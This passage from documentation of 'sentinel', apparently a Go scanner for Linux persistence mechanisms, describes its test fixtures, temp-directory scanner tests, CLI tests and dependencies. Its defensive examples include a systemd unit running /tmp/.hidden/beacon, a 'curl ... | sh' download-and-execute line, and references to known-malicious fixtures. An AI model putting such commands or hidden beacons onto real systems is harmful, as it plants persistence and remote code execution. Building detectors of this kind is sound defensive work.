├── preload/          # ld.so.preload entries
├── kernel/           # modules-load.d and modprobe.d configs
├── udev/             # Udev rules with RUN+=
├── initd/            # Init scripts and rc.local
├── xdg/              # .desktop files
├── atjob/            # At job spool files
├── motd/             # MOTD scripts
├── pam/              # PAM configs
├── logrotate/        # Clean and malicious logrotate configs
├── generator/        # Generator executables
├── completion/       # Bash completion scripts
├── netifhook/        # Network interface hooks
└── etc/ home/ root/ var/   # Links to the fixtures above
```

The last four directories contain no fixtures of their own. Their links put the fixtures where they would be on a real system, for example `testdata/etc/cron.d/updater`, so testdata can be scanned like one:

```bash
sentinel scan --root testdata
```

`TestRunAll_FixturesReachEveryScanner` does the same and fails when one of the 17 scanners reports nothing.

Other tests build a small filesystem in t.TempDir(), put each file at its real path, and point the scanner at it:

```go
func TestSystemdScanner_LinkedUnit(t *testing.T) {
    tree := t.TempDir()
    plantLink(
        t, tree, "/etc/systemd/system/app.service",
        "/opt/app/app.service",
    )
    plantFile(
        t, tree, "/opt/app/app.service",
        "[Service]\nExecStart=/tmp/.hidden/beacon\n",
    )

    assertTitles(
        t, scanTree(t, &SystemdScanner{}, tree),
        "MEDIUM Suspicious ExecStart: temporary directory reference",
    )
}
```

The scanner has no idea it's running against a temp directory. It asks its Root for `/etc/systemd/system` and gets the files below the temp path. This is why every scanner takes a root parameter instead of opening absolute paths.

`plantFile()` gives the file an old modification time, so that "recently modified" findings do not get in the way. `assertTitles()` compares the whole list of severities and titles. A test like this fails when a finding is missing, and also when there is one too many.

`assertFixture()` does all of this for a file from testdata. It takes the place where the file would be on a real system, the fixture, and the expected findings:

```go
func TestMOTDScanner_SuspiciousScript(t *testing.T) {
    assertFixture(
        t, &MOTDScanner{}, "/etc/update-motd.d/99-status",
        "motd/suspicious-motd",
        "MEDIUM temporary directory reference",
        "HIGH download-and-execute chain",
    )
}
```

Exact titles matter more than they seem to. Suppose a test plants a unit with `curl ... | sh` in one line and `/tmp/.hidden/stage1` in another, and then asks for a finding of medium severity or above. The first line is rated high, so the test passes even if the second is never looked at. When you write a test, break the code it covers and run it once. If it still passes, it checks something else.

### Testing the Command Line

The tests in `internal/cli` run whole commands, such as `sentinel baseline diff --root <temp dir> --json`, and look at what a user would get: stdout, stderr and the exit code. The commands and their flags are package variables, so a second run inside one process still has the settings of the first. Each run therefore gets a process of its own. There is no need to build sentinel for that, because the test binary contains all of its code:

```go
func TestMain(m *testing.M) {
    if os.Getenv(runAsSentinel) != "" {
        Execute()
        return
    }
    os.Exit(m.Run())
}
```

`runCommand()` starts the test binary again with that variable set, and the copy behaves like sentinel. Its stdout is a pipe, just as in `sentinel scan | less`, so the tests also see whether colors and the spinner stay away from it.

### Running Tests

```bash
go test -race ./...
```

The `-race` flag enables the race detector, which is essential because scanners run concurrently. Any unsafe access to shared state during RunAll() will cause a test failure with a detailed goroutine trace. It needs a C compiler. Without one Go answers `-race requires cgo`, and `go test ./...` runs the same tests without the detector. `install.sh` leaves the flag out for that reason, because a machine that only runs sentinel often has no compiler.

## Dependencies

### Why Each Dependency

- **github.com/spf13/cobra v1.10.2**: CLI framework. Provides subcommands, persistent flags, help generation. The standard choice for Go CLI tools
- **github.com/fatih/color v1.19.0**: Terminal color output. Handles ANSI codes and Windows compatibility. The most widely used Go terminal color library
- **golang.org/x/sync v0.25.0**: Provides errgroup for structured goroutine coordination. Part of the Go extended standard library

Zero dependencies in the scanning logic. cobra and color are CLI/UI concerns. errgroup is concurrency infrastructure.

## Next Steps

You've seen how the code works. Now:

1. **Try the challenges** - [04-CHALLENGES.md](./04-CHALLENGES.md) has extension ideas from adding new scanners to YARA integration
2. **Run against testdata** - `sentinel scan --root testdata` exercises the pattern engine against known-malicious fixtures
3. **Add a scanner** - Pick a persistence mechanism not covered (Docker, containerd, cloud-init) and implement it following the existing pattern
